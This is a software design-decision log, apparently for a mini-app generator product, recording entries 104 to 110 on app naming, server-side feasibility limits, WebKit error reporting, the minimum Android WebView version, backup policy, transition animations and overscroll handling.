### 104. The plan names the app, and the harness keeps the name `[BUILT — openspec: proposed-app-name; issues #170, #226]`

A tile being made read "Timer for my" and turned into "Pour Timer" at the end. The rewrite of a new app now proposes a name of at most 24 characters. It is the plan's first row,
which the person can change, and it goes back with the build. The app is delivered under it whatever name the generator declared.

- **An optional field, no new protocol level.** An older client strips it and sends none, and its app is named by the generator as before.
- **A name that can't be used is no name.** One rule on both sides reads it; it refuses no request and costs no model call. A long one isn't cut: half a name reads as a mistake.
- **A change proposes none.** ***Rejected:*** refusing a wrong `defineApp` name with a repair, a paid call for a label; sending the installed names to avoid a double, which tells
  the server more than it needs, when two apps may share a name already.

### 105. The server, not the model, decides that an app can't be made `[BUILT — issue #125; amends #93's output limits]`

Asked for the verdict itself, the clarify model refused nearly every request with one impossible extra: 80 of 80 in a measured set, "a chore wheel that pings my roommates" among them. It now only
lists what a request asks for and which parts an app can't do, at most 12, and code turns the list into a limit or questions: a limit only when nothing the person asked for is left and useful on its
own. Measured afterwards on the same model: 0 of 80 extras refused, 60 of 60 real limits kept.

- **The plan says what is left out,** in a last row the server checks against the rewrite's own list. The row is marked, so the app shows it without an edit control.
- **When nothing is left** and clarify gave no limit, the answer is `422 content_policy` with its own sentence. The released app goes back to Describe with the words kept; a new code would have
  left it on a page whose only button is "Try again".
- **Raw model text never reaches the plan page.** A reply that can't be read is asked for again, then fails.
- **Where the line is:** "remind me to drink water every hour" is a limit; "track my water and remind me" is not.

### 106. On WebKit an app's error is named by the runtime, not read from the event `[BUILT — issue #102; extends #37, amends nothing in #35 or #92]`

WebKit withholds every uncaught error of an opaque-origin document, which is what the mini-app's frame is: the window's `error` event says "Script error." and carries no error. So every error on an
iPhone was reported as "Other". The runtime now routes them through one `reportError`, replaced before React captures it and locked. It holds the class name while the event is dispatched, never the value
or its message. The CSP and the frame's origin stay as they are.

- **What goes through it:** event handlers (React), `setTimeout`, `setInterval`, `requestAnimationFrame`, `queueMicrotask` and `ResizeObserver` callbacks, and the app's loading code.
- **What stays nameless, as `NonError`:** a DOM listener an app adds by hand, other observers, a bundle that does not compile, and iOS before 15.4, which has no `reportError`.
- **The "ResizeObserver loop" notice is no error.** The loader leaves out only a nameless event that comes right after ResizeObserver callbacks, before any later task.
- **App code can't reach it.** The naming functions travel on a transient global the loader erases before app code runs. The containment verdict does not use the report.
- ***Rejected:*** ignoring every nameless "Script error.", which would hide real errors; giving the frame a real origin, which would undo #35.

### 107. The oldest Android WebView an app opens in is Chromium 109 `[DECIDED — owner's delegation, 2026-12-31; issue #249]`

WebView 91, on the Android 10 image, crashes as an app opens. 109 is the oldest one in which the examples ran and the leak rig heard nothing; 92 to 108 were not measured. 151 and older lack one
protection of #92 and stay allowed until shared apps launch. Below 109 no WebView is created, and a page says what to update.

- **An unreadable version opens apps.** A maker's build Whim can't read is far likelier recent than ancient, and refusing it would take every app away with nothing the person could do.
- **A WebView that can't be loaded gets the page:** creating one would crash Whim. ***Rejected:*** raising `minSdkVersion`; the WebView updates apart from Android.

### 108. What a phone's own backup takes `[DECIDED — owner's delegation, 2026-12-31; issue #72]`

Android: nothing, neither to the cloud nor to a new phone, stated in `allowBackup`, `fullBackupContent` and `dataExtractionRules`, because from Android 12 a maker's transfer may ignore the first. iOS:
the default, so an iPhone's own backup can include apps, saved values and the Whim ID. ***Rejected for now:*** backing up on Android, which would also move the phone's ID and storage without Whim knowing;
sync, if it comes, is a choice of its own.

### 109. What moves shows its content the whole way, and an app that isn't live has one stand-in `[DECIDED — owner, 2027-01-01; issues #343, #344; amends #75's 600 ms cap and its covered open and close]`

On a phone, a tile grew into a blank screen and the app appeared only after the zoom; closing, a blank screen shrank. The sheets did the same. The owner asked that what
grows and shrinks be the thing itself. So no blank surface ever grows, shrinks, rises or falls: between Home and the screen it is the app's live page, and a sheet carries
its real page, laid out at its final size, scaled evenly and cut to the shape.

- **The 600 ms cap of #75 is dropped.** An unpainted page is an empty one, so only this launch's stamped `paint` shows it. Without a paint the startup deadline ends the
  wait on the crash screen. It runs from the open, and again from the delivery.
- **One stand-in for every state in which an app isn't live,** the owner's wish: opening, a Reload, an open with no tile, the last of the way back into the tile. It is
  the app's icon on its `bg`, drawn in one file (`AppStandIn`), so its look can be replaced without touching a caller. If the icon doesn't please, the next candidate is
  an idle screen made from the app's own last screen: box positions only, read as untrusted input. Failure screens stay as they are.
- **Home is drawn under the WebViews.** Over them, something opaque had to cover the page before Home could show. The page is now cut by two nested boxes that move by
  transforms, and its realm ends only once it is in its tile.
- **Home dims behind the moving app** by the sheets' scrim, as far as the app is out of its tile, and the app covers the status-bar strip too: the two share one `bg`, so without
  it the app had no edge and seemed to wipe Home out. Not under Reduce Motion or with no tile. ***Rejected:*** half the scrim (no edge in dark); a shadow (can't be told from the scrim,
  and costs a layout pass a frame).
- **Touches follow the picture.** One on the moving app is the app's, one beside it is Home's, and the painted page takes its own from 8 pt short of the screen.
- ***Rejected:*** holding the tap until the page has painted (118 ms on a warm WebView, over a second on a cold one, so every open would wait or still need the icon);
  resizing the clip on each frame, a layout pass a frame.

### 110. A mini-app's page keeps its drags, except while the outer page can be panned `[DECIDED — owner's report, 2027-01-01; issue #342]`

An app that fits the phone could be dragged about, and in a tall one a drag down and then up scrolled nothing. On iOS the WebView's own scroll view bounced and kept the
touch; in Chromium a drag that begins where the app can't scroll stays with the outer page until the finger lifts. So the WebView never bounces or stretches, and the
app's document has `overscroll-behavior: none`. The outer page lifts that while it can itself be panned (zoomed in, or under the iOS keyboard), by a message the app's
frame accepts from its parent window only. It changes one style; the CSP stays as it is.

- ***Rejected:*** containing the drags always: a zoomed app, or one under the iOS keyboard, can't reach its own top and end (measured on both engines). Turning the
  WebView's scrolling off, without a trial: zoom and keyboard panning are that scrolling.
